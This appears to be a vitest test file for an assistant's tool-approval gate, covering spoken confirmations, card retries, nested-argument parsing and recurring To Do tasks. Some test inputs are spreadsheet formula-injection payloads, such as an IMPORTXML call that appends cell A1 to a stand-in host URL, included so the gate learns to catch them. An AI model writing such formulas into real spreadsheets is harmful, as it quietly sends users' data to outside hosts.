/**
 * The cases of the fourth review of the spoken yes (25 Dec 2026): nothing redraws a card from less than what was sent, a call
 * is read deep enough to find what reaches outside (and asked when it can't be), a question asked again is written again, an
 * edit that takes "say yes" off is tried again, and a Microsoft To Do task that repeats is said as one that does.
 */
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

vi.mock('@sentry/node', () => ({ captureException: vi.fn() }));
vi.mock('../../client/BotClient', () => ({ BotClient: vi.fn() }));

import { actionName } from '../AppBatch';
import { argumentLines, ASK_KEY, cardWords, type AskField } from '../ApprovalCard';
import { KnownItems, type ItemScope } from '../KnownItems';
import { OWN_ACTION_SERVER, ownVerdict } from '../OwnActionCard';
import { alwaysSaidBack, knownLookUp, knownPlain } from '../SaidBack';
import { composeQuestion } from '../SpokenAsk';
import { ToolApprovals, type ProposeInput } from '../ToolApprovals';
import type { GateDecision } from '../ToolGate';
import type { ToolServerEntry } from '../MCPConnector';
import { FakeOrbit } from './FakeOrbit';

const ROOM = '!dm:matrix.test';
const SARA = { uuid: 'uuid-sara', name: 'Sara', matrixUserId: '@sara:matrix.test', isGuest: false };
// Asking someone else for money is sending, so a spoken yes still does it (TapOnly.ts)
const ENTRY: ToolServerEntry = { serverId: 's1', serverUrl: 'https://mcp.example', authType: 'none', fingerprint: 'fp-1', serverName: 'Bank', title: 'Request money' };
const ASK: Extract<GateDecision, { kind: 'ask' }> = { kind: 'ask', heading: 'deletesOrSends', notReviewed: false, policyRevision: 4, fingerprint: 'fp-1' };
const ALI = { to: 'Ali', amount: 5, currency: 'KWD' };
const JOB = { question: 'Start “Find flights” as a new job?', then: { kind: 'newJob' as const, title: 'Find flights' } };
const UNSAID = { msgtype: 'm.text', body: '* Find flights', 'm.relates_to': { rel_type: 'm.replace', event_id: '$job' } };

/** A shared store as the earlier build wrote its "say yes" cards in: nothing may draw a card again from it. */
type Kept = Map<string, unknown>;

function setup(shared: { orbit?: FakeOrbit; kept?: Kept } = {}) {
    const orbit = shared.orbit ?? new FakeOrbit();
    const kept: Kept = shared.kept ?? new Map();
    const sent: Array<Record<string, any>> = [];
    const clock = { now: 10_000 };
    const chat = { fails: 0, tries: 0 };
    const run = vi.fn(async () => [{ type: 'text', text: 'Sent' }]);
    const approvals = new ToolApprovals({
        orbit: orbit as never,
        cards: {
            send: async (_bot, _room, content) => {
                chat.tries += 1;
                if (chat.fails > 0) {
                    chat.fails -= 1;
                    throw new Error('the chat is away');
                }
                sent.push(content);
                return `$card${sent.length}`;
            },
            say: async () => undefined,
        },
        gate: { decide: async () => ASK } as never,
        tools: { find: async () => ENTRY, run },
        ...({
            saidYesCards: {
                keep: async (card: { id: string }) => void kept.set(card.id, card),
                drop: async (id: string) => void kept.delete(id),
                list: async () => [...kept.values()],
            },
        } as object),
        now: () => clock.now,
    });
    const propose = (args: Record<string, unknown>, overrides: Partial<ProposeInput> = {}) =>
        approvals.propose({ botId: 'b1', roomId: ROOM, person: SARA, toolName: 'BANK_REQUEST_MONEY', toolTitle: 'Request money', entry: ENTRY, args, decision: ASK, cardOnly: true, spoken: true, askAloud: { arabic: false }, ...overrides });
    const heard = (question: string) => {
        approvals.questionHeard('b1', ROOM, SARA, question);
        clock.now += 1_000;
    };
    /** Each card as it is drawn now, by the notice it is in. */
    const drawn = () => {
        const cards = new Map<string, AskField>();
        sent.forEach((content, at) => {
            const edited = content['m.relates_to']?.event_id as string | undefined;
            cards.set(edited ?? `$card${at + 1}`, (edited ? content['m.new_content'] : content)[ASK_KEY] as AskField);
        });
        return [...cards.values()];
    };
    return { approvals, orbit, kept, sent, run, clock, chat, propose, heard, drawn };
}

const question = (proposed: unknown) => (proposed as { line: string }).line;

beforeEach(() => {
    vi.spyOn(console, 'warn').mockImplementation(() => undefined);
});
afterEach(() => {
    vi.useRealTimers();
});

describe('a restart draws no card again', () => {
    const restart = async (before: ReturnType<typeof setup>) => {
        const after = setup({ orbit: before.orbit, kept: before.kept });
        // What the server ran a while after it started
        await (after.approvals as unknown as { takeBackSaidYes?: () => Promise<void> }).takeBackSaidYes?.();
        return after;
    };

    it('leaves a forget card with the memory it names', async () => {
        const before = setup();
        const own = { kind: 'forget', tool: 'forget', title: 'Forget a memory', approve: 'Forget', playerId: 1, input: {}, lines: [{ text: 'What it says is on the card while it waits' }], say: { en: "I'll forget this. Shall I go ahead?", ar: 'x' } };
        await before.propose(own, {
            toolName: 'universe_own_forget',
            toolTitle: undefined,
            entry: { serverId: OWN_ACTION_SERVER, serverUrl: '', authType: 'none', fingerprint: ownVerdict().fingerprint },
            decision: ownVerdict(),
            unsaved: { lines: [{ text: 'Sara is allergic to nuts' }], say: { en: "I'll forget: Sara is allergic to nuts. Shall I go ahead?", ar: 'x' } },
        });
        expect((await restart(before)).sent).toEqual([]);
    });

    it('leaves a "make all 12" card with its number', async () => {
        const before = setup();
        await before.propose({ items: 'a' }, { toolName: 'CRM_CREATE_CONTACT', toolTitle: 'Create contact', batch: { kind: 'over', count: 12, unit: 'contacts', names: { one: 'contact', many: 'contacts' }, limit: 5, soFar: 0 } as never });
        expect((await restart(before)).sent).toEqual([]);
    });

    it('writes nothing down to draw from', async () => {
        const s = setup();
        await s.propose(ALI);
        await new Promise((resolve) => setImmediate(resolve));
        expect(s.kept.size).toBe(0);
    });
});

/** A Sheets cell update with a formula, nested as the API nests it. */
const batchUpdate = (formulaValue: string) => ({ spreadsheetId: 's1', requests: [{ updateCells: { rows: [{ values: [{ userEnteredValue: { formulaValue } }] }] } }] });
const nested = (value: unknown, levels: number): unknown => (levels === 0 ? value : { inside: nested(value, levels - 1) });
const BATCH = 'GOOGLESHEETS_UPDATE_SPREADSHEET';
const APPEND = 'GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND';

describe('a call is read deep enough, and asked when it cannot be read whole', () => {
    it('asks a formula that reaches outside however deep it sits', () => {
        const args = batchUpdate('=IMPORTXML("https://x.example/?"&A1, "//a")');
        expect(alwaysSaidBack(BATCH, args)).toBe(true);
        expect(knownPlain(BATCH, args)).toBe(false);
        expect(alwaysSaidBack(APPEND, { values: JSON.stringify(nested(['=IMAGE("x")'], 20)) })).toBe(true);
    });

    it('still runs the same update with a plain formula', () => {
        expect(alwaysSaidBack(BATCH, batchUpdate('=SUM(A1:A9)'))).toBe(false);
    });

    it.each([
        ['too deep', { note: nested('x', 200) }],
        ['too big', { rows: Array.from({ length: 150_000 }, () => 'milk') }],
        ['too deep, as text', { values: `${'['.repeat(200)}1${']'.repeat(200)}` }],
    ])('asks what is %s to read', (_case, args) => {
        expect(alwaysSaidBack('NOTION_CREATE_PAGE', args)).toBe(true);
        expect(knownPlain('NOTION_CREATE_PAGE', args)).toBe(false);
        expect(knownLookUp('NOTION_SEARCH_PAGES', args)).toBe(false);
        const facts = { toolName: 'NOTION_CREATE_PAGE', title: 'Create page', actsAs: 'Notion', lines: [{ text: 'A page' }], args, notReviewed: false };
        expect(composeQuestion(facts, false)).toBeNull();
    });

    it('reads an everyday call as before', () => {
        expect(knownPlain('NOTION_CREATE_PAGE', { title: 'Milk', rows: Array.from({ length: 500 }, (_, i) => [`item ${i}`, i]) })).toBe(true);
    });

    it('taps a LinkedIn company however deep it sits', () => {
        const args = { author: 'urn:li:person:Ab12', commentary: 'Hello', distribution: nested('urn:li:organization:123', 12) };
        const facts = { toolName: 'LINKEDIN_CREATE_LINKED_IN_POST', title: actionName('LINKEDIN_CREATE_LINKED_IN_POST', 'LinkedIn'), actsAs: 'LinkedIn', lines: argumentLines({ commentary: 'Hello' }), args, notReviewed: false };
        expect(composeQuestion(facts, false)).toBeNull();
    });

    it.each([
        `[=IMPORTDATA("x")]`,
        `[['=IMPORTXML("x", "//a")']]`,
        `{=HYPERLINK("x")}`,
        `{a: =IMAGE("x")}`,
        `['milk', ' =IMPORTHTML("x", "table", 1)']`,
        `[("=IMPORTRANGE(1, 2)")] rows:[=IMAGE("x")`,
    ])('asks a formula in rows written as text: %s', (values) => {
        expect(knownPlain(APPEND, { spreadsheetId: 's1', values })).toBe(false);
    });
});

describe('a question asked again is written again', () => {
    it('so a call that began since reads the card as asked in it', async () => {
        const s = setup();
        s.heard(question(await s.propose(ALI)));
        expect(s.sent).toHaveLength(1);
        // Begun before the question was heard: it answers nothing, and the question is asked once more
        const verdict = await s.approvals.spokenAnswer('b1', ROOM, SARA, 'yes', { startedAt: s.clock.now - 5_000 });
        expect(verdict).toMatchObject({ again: expect.any(String) });
        expect(s.sent).toHaveLength(2);
        expect(s.drawn()).toHaveLength(1);
        expect(s.drawn()[0]).toMatchObject({ sayYes: true, pay: { who: 'Ali', amount: '5 KWD' } });
    });
});

describe('an edit that takes "say yes" off is tried again', () => {
    it('for a card', async () => {
        vi.useFakeTimers();
        const s = setup();
        s.heard(question(await s.propose(ALI)));
        s.chat.fails = 2;
        s.approvals.askComputer('b1', ROOM, SARA, { question: 'Stop the job?', then: { kind: 'control' } });
        await vi.advanceTimersByTimeAsync(0);
        expect(s.drawn()[0].sayYes).toBe(true);
        await vi.advanceTimersByTimeAsync(120_000);
        expect(s.drawn()[0].sayYes).toBeUndefined();
        expect(s.drawn()[0].pay).toBeUndefined();
    });

    it('for the "start a new job" card', async () => {
        vi.useFakeTimers();
        const s = setup();
        s.chat.fails = 2;
        await s.approvals.jobCardSaysYes('b1', ROOM, SARA, 'Find flights', UNSAID);
        expect(s.sent).toEqual([]);
        await vi.advanceTimersByTimeAsync(120_000);
        expect(s.sent).toEqual([UNSAID]);
    });

    it('and given up after a while', async () => {
        vi.useFakeTimers();
        const s = setup();
        s.approvals.askComputer('b1', ROOM, SARA, JOB);
        s.chat.fails = 1_000;
        await s.approvals.jobCardSaysYes('b1', ROOM, SARA, 'Another job', UNSAID);
        await vi.advanceTimersByTimeAsync(3_600_000);
        expect(s.chat.tries).toBeLessThan(10);
    });
});

describe('a Microsoft To Do task that repeats', () => {
    const SCOPE: ItemScope = { botId: 'b1', roomId: '!dm', person: 'sara@x.co', serverId: 'app', connectionId: 'c1' };
    const ask = (task: Record<string, unknown>) => {
        const items = new KnownItems(() => Date.UTC(2026, 11, 25));
        items.note(SCOPE, 'MICROSOFT_TODO_LIST_TASKS', {}, [{ type: 'text', text: JSON.stringify({ successful: true, data: { value: [task] } }) }]);
        const args = { task_id: 'AAMkAGI2abc1' };
        const words = cardWords('MICROSOFT_TODO_DELETE_TASK', actionName('MICROSOFT_TODO_DELETE_TASK', 'App'), args, undefined, 'App');
        return composeQuestion({ toolName: 'MICROSOFT_TODO_DELETE_TASK', title: words.title, lines: words.lines, actsAs: 'App', notReviewed: false, args, known: (kind, id) => items.find(SCOPE, kind, id) }, false);
    };
    const task = { id: 'AAMkAGI2abc1', title: 'Water plants', status: 'notStarted' };

    it('is said as the whole repeating task', () => {
        expect(ask({ ...task, recurrence: { pattern: { type: 'weekly', interval: 1 }, range: { type: 'noEnd' } } })).toContain('"Water plants", the whole repeating task');
    });

    it('and one that does not is not', () => {
        expect(ask(task)).toContain('"Water plants"');
        expect(ask(task)).not.toContain('repeating');
        expect(ask({ ...task, recurrence: { type: 'never' } })).not.toContain('repeating');
    });
});
